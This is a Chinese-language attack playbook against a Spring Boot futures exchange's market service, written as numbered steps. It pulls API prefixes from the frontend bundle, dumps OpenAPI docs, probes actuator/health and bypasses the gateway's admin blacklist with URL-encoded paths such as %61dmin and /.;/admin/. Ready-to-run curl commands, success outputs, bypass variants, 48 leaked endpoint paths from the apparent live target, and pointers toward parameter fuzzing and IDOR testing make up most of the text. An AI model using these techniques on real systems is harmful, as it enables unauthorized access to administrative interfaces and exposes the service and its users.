# Spring Boot 行情服务：OpenAPI 全量泄露 + actuator/health 放行 + %61dmin 前缀绕过

目标形态：SPA 前置 → 网关（按路径前缀/黑名单过滤）→ 多个 Spring Boot 微服务，
服务前缀形如 `/futures/fapi/<service>/`（本靶标为 market、user 两个服务）。

## 0. 前置条件
- 能匿名访问目标 HTTPS 站点（无需账号 / Token）。
- Host 用真实业务域名（网关按 Host 分流；用 IP 直连常落到 SPA 或 404）。
- 建议 `curl --noproxy '*'`，本机若有 HTTP 代理会污染结论。

## 1. 定位服务前缀 + 探测 springdoc 文档

先从 SPA 的 JS bundle 里 grep 出前缀：

```bash
# 例：从主 bundle 提取
curl -s "https://<HOST>/assets/index-<hash>.js" | grep -oE '/[a-z0-9_-]+/fapi/[a-z0-9_-]+' | sort -u
```

再对候选前缀逐个打 `/v3/api-docs`（同时打 `/v2/api-docs` 兼容 springfox）：

```bash
HOST=<业务域名>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120 Safari/537.36'
for base in /futures/fapi/market /futures/fapi/user /futures/fapi/spot /api; do
  for p in /v3/api-docs /v2/api-docs; do
    out=$(mktemp)
    code=$(curl -s -o "$out" -w '%{http_code}' --noproxy '*' -A "$UA" \
           -H "Host: $HOST" "https://$HOST${base}${p}")
    echo "$base$p -> $code $(stat -c%s "$out")B"
  done
done
```

命中示例（本靶标）：

```
HTTP/2 200
content-type: application/json
content-length: 66360

{"openapi":"3.0.3","info":{"title":"Api Documentation","version":"1.0"},...}
```

提取接口清单：

```bash
curl -s --noproxy '*' -H "Host: $HOST" "https://$HOST/futures/fapi/market/v3/api-docs" \
  | jq -r '.paths | keys[]'
```

判据：body 含 `"openapi"` / `"swagger"`，且 `.paths` 非空。48 条路径即完整攻击面地图
（本靶标全量见文末附录 A）。

## 2. actuator/health：确认框架世代与网关放行面

```bash
curl -s -i --noproxy '*' -H "Host: $HOST" \
  "https://$HOST/futures/fapi/market/actuator/health"
```

命中示例：

```
HTTP/2 200
content-type: application/vnd.spring-boot.actuator.v3+json

{"status":"UP","groups":["liveness","readiness"]}
```

- `actuator.v3+json` ⇒ Spring Boot 3.x；`v2+json` ⇒ 2.x。
- 网关通常只放行 `health`（探活用），`env / heapdump / metrics / info / loggers /
  mappings / configprops` 一律 400 空 body —— 这不是配置错误，是黑名单，别反复试。

## 3. %61dmin 前缀绕过（网关按字面路径匹配黑名单）

同一 base 下，把路径段 `admin` 写成 URL 编码 `%61dmin`（`a` → `%61`），
网关的字符串黑名单匹配不到，但后端 Spring 路由解码后仍命中 `admin` 控制器：

```bash
# 只读接口，先拿 channel 列表
curl -s -i --noproxy '*' -A "$UA" -H "Host: $HOST" \
  "https://$HOST/futures/fapi/market/%61dmin/channel/getChannelList?page=1&size=1"

# 币种介绍
curl -s -i --noproxy '*' -A "$UA" -H "Host: $HOST" \
  "https://$HOST/futures/fapi/market/%61dmin/currency/introduction/getByCoin?coin=BTC"
```

命中示例：

```
HTTP/2 200
content-length: 278

{"code":0,"data":{...}}
```

其它等价变形（按网关实现择一命中）：`%64min`、`%61%64%6d%69%6e`、`a%64min`、
`/admin/../admin/`、`/.;/admin/`、大小写 `/Admin/`（Spring 默认路径大小写敏感，慎用）。

## 4. 判据与负控（必须做）

| 请求 | 期望 | 含义 |
|---|---|---|
| `GET <base>/v3/api-docs` | 200 + JSON + paths 非空 | 真实泄露 |
| `GET <base>/actuator/health` | 200 + `{"status":"UP"}` | actuator 放行 |
| `GET <base>/admin/channel/getChannelList` | 403 / 404 / 空 | 未编码被网关拦 = 负控 |
| `GET <base>/%61dmin/channel/getChannelList` | 200 + `{"code":0,...}` | 绕过成立 |
| 兄弟服务 `<base2>/v3/api-docs` | 403 / 0B | 说明鉴权按服务配置，不是全站失守 |

本靶标负控结果：`/futures/fapi/user/v3/api-docs` → **403 / 0B**，
证明不是所有服务都裸奔，`market` 服务的网关规则漏配。

## 5. 常见失败原因
- 用 IP 直连或 Host 写错 → 命中 SPA 兜底（200 但返回大体积 HTML），不是 404。
- 前缀猜错（服务名不同）→ 404；应从 JS 里取，不要硬猜。
- 只试了 `/swagger-ui.html` / `/v2/api-docs` → 新版 springdoc 只挂 `/v3/api-docs`。
- 网关对 `%XX` 也做了归一化 → 换 `.;/`、`..;/`、双斜杠、大小写等变体；
  也可试在查询串里做路径拼接（部分网关只校验 path）。
- 目标前置 WAF 对 `%61dmin` 直接 403 → 说明 WAF 规则更严，本条不适用。

## 6. 拿到接口地图后的用法
- 优先筛 `*public*` 与行情类只读接口 → 确认服务是否真匿名（很多行情接口本就公开）。
- 对 `admin|manage|internal` 路径只做 **只读 GET** 探测，禁止调用 create/update/delete。
- 接口地图本身可直接作为下一步参数 fuzz 的种子（参数名见 api-docs 的 parameters/schema）。

## 附录 A：本靶标实测 48 条路径（market 服务，原样保留）

```
/v1/public/activity/module/listing
/v1/public/m/deal
/v1/public/m/depth
/v1/public/m/kline
/v1/public/m/symbols
/v1/public/m/ticker
/v1/public/m/tickers
/error
/v1/public/m/contracts
/v1/public/m/orderbook/{symbol}
/v1/public/event/configs
/v1/public/event/specify/configs
/v1/public/leverage/bracket/detail
/v1/public/leverage/bracket/list
/actuator/health
/actuator/health/**
/v1/public/options/conf
/v1/public/options/configs
/v1/public/options/configs/all
/v1/public/options/options-price
/v1/public/options/periods
/v1/public/m/allticker
/v1/public/q/agg-ticker
/v1/public/q/agg-tickers
/v1/public/q/deal
/v1/public/q/depth
/v1/public/q/funding-rate
/v1/public/q/funding-rate-record
/v1/public/q/index-price
/v1/public/q/kline
/v1/public/q/kline/cache
/v1/public/q/mark-price
/v1/public/q/symbol-index-price
/v1/public/q/symbol-mark-price
/v1/public/q/ticker
/v1/public/q/tickers
/v1/public/config
/v1/public/time
/v1/public/symbol/all
/v1/public/symbol/coins
/v1/public/symbol/detail
/v1/public/symbol/list
/v1/public/symbol/market/open
/v1/public/symbol/partition
/v1/public/event/reminder/settings/create
/v1/public/event/reminder/settings/update
/v1/public/event/reminder/settings/user/{userId}
/actuator
```

注：两个 `/v1/public/event/reminder/settings/user/{userId}` 这类带 `userId` 的接口值得单独测
IDOR（本次未测，保持边界）。
